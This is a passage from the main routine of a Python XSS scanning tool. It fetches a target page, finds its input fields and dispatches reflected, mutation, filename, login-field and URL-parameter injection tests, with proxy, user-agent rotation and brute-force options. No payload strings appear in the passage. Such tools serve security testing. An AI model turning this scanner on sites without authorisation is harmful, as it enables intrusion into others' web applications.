            console.print("[yellow]Example: https://target.com/page?search=X&token=Y[/yellow]")
    elif args.url_param:
        console.print("[bold blue]Analyzing URL parameters...[/bold blue]")
        url_analysis = url_analyzer.analyze_url(args.url)
        if args.verbose:
            url_analyzer.display_analysis(url_analysis)
        url_results = await test_url_parameters(
            args.url, payloads, cookies, user_agents,
            proxies, args.ssl_verify, args.verbose or args.verbose_all,
            args.brute, args.concurrent, args.timeout, args.batch_size, args.batch_delay
        )
        if url_results:
            with open("url_parameter_results.json", "w") as f:
                json.dump({'url': args.url, 'results': url_results, 'timestamp': time.time()}, f, indent=2)
            console.print("[green]Results saved to url_parameter_results.json[/green]")

    if args.interactive:
        console.print("[bold blue]INTERACTIVE MODE[/bold blue]")
        test_methods = ['GET', 'POST']
        page_content = None
        working_method = args.method
        for test_method in test_methods:
            console.print(f"[dim]Trying {test_method} request...[/dim]")
            for current_user_agent in user_agents:
                try:
                    headers = {'User-Agent': sanitize_user_agent(current_user_agent)}
                    ssl_context = ssl.create_default_context()
                    if args.ssl_cert and args.ssl_key:
                        ssl_context.load_cert_chain(args.ssl_cert, args.ssl_key)
                    async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=ssl_context)) as session:
                        if test_method == 'GET':
                            async with session.get(args.url, headers=headers,
                                                 proxy=proxies.get('http') if proxies else None,
                                                 ssl=args.ssl_verify) as response:
                                if response.status != 405:
                                    page_content = await response.text()
                                    working_method = 'GET'
                                    break
                        else:
                            async with session.post(args.url, headers=headers,
                                                  proxy=proxies.get('http') if proxies else None,
                                                  ssl=args.ssl_verify) as response:
                                if response.status != 405:
                                    page_content = await response.text()
                                    working_method = 'POST'
                                    break
                except Exception:
                    continue
            if page_content:
                break
        if not page_content:
            console.print("[bold red]Failed to fetch page content with any method.[/bold red]")
            return
        console.print(f"[green]Successfully connected using {working_method}[/green]")
        input_fields = get_string_input_fields(page_content)
        if not input_fields:
            console.print("[bold yellow]No input fields found.[/bold yellow]")
            return
        console.print(f"[bold green]{len(input_fields)} input fields found[/bold green]")
        await interactive_injection_mode(
            args.url, payloads, cookies, user_agents, working_method,
            proxies, args.ssl_cert, args.ssl_key, args.ssl_verify,
            args.verbose, args.verbose_all, args.seconds,
            brute_mode=args.brute, max_concurrent=args.concurrent,
            timeout=args.timeout, batch_size=args.batch_size,
            batch_delay=args.batch_delay, max_retries=args.retries,
            verify_headless=args.verify_headless,
            headless_timeout=args.headless_timeout,
        )
        return

    page_content = None
    for current_user_agent in user_agents:
        page_content = await get_page_content(args.url, current_user_agent, proxies, args.ssl_cert, args.ssl_key, args.ssl_verify)
        if page_content:
            break
    if not page_content:
        console.print("[bold red]Failed to fetch page content.[/bold red]")
        sys.exit()
    input_fields = get_string_input_fields(page_content)
    console.print(f"[bold green]{len(input_fields)} input fields found[/bold green]")
    if args.filemode:
        console.print("[bold blue]Testing Filename XSS[/bold blue]")
        await test_filename_xss(args.url, input_fields, cookies, user_agents, proxies, args.ssl_verify)
    if args.mXSS:
        console.print("[bold blue]Testing Mutation XSS[/bold blue]")
        await test_mutation_xss(
            args.url, input_fields, cookies, user_agents,
            args.method, proxies, args.ssl_cert, args.ssl_key,
            args.ssl_verify, args.verbose, args.verbose_all,
            args.seconds, payload_filters=args.filter
        )
    if args.fieldname:
        field_found = False
        for f in input_fields:
            if args.fieldname.lower() in f.get('name', '').lower() or args.fieldname.lower() in f.get('id', '').lower():
                field_found = True
                console.print(f"[bold yellow]Testing field: {args.fieldname}[/bold yellow]")
                break
        if not field_found:
            console.print(f"[bold red]Field '{args.fieldname}' not found[/bold red]")
    if args.login:
        console.print(f"[bold green]Testing login fields[/bold green]")
        await test_login_input_fields(
            args.url, payloads, cookies, user_agents, input_fields,
            proxies, args.verbose, args.verbose_all, args.seconds, args.filter,
            brute_mode=args.brute, max_concurrent=args.concurrent,
            timeout=args.timeout, batch_size=args.batch_size,
            batch_delay=args.batch_delay, max_retries=args.retries
        )
    if not args.interactive:
        console.print(f"[bold green]Testing all forms with {len(payloads)} payloads[/bold green]")
        await test_all_forms(
            args.url, payloads, args.threat, cookies, user_agents,
            args.method, proxies, args.ssl_cert, args.ssl_key, args.filter,
            args.ssl_verify, args.verbose, args.verbose_all, args.seconds,
            brute_mode=args.brute, max_concurrent=args.concurrent,
            timeout=args.timeout, batch_size=args.batch_size,
            batch_delay=args.batch_delay, max_retries=args.retries,
            verify_headless=args.verify_headless,
            headless_timeout=args.headless_timeout,
        )


if __name__ == "__main__":
    asyncio.run(main())
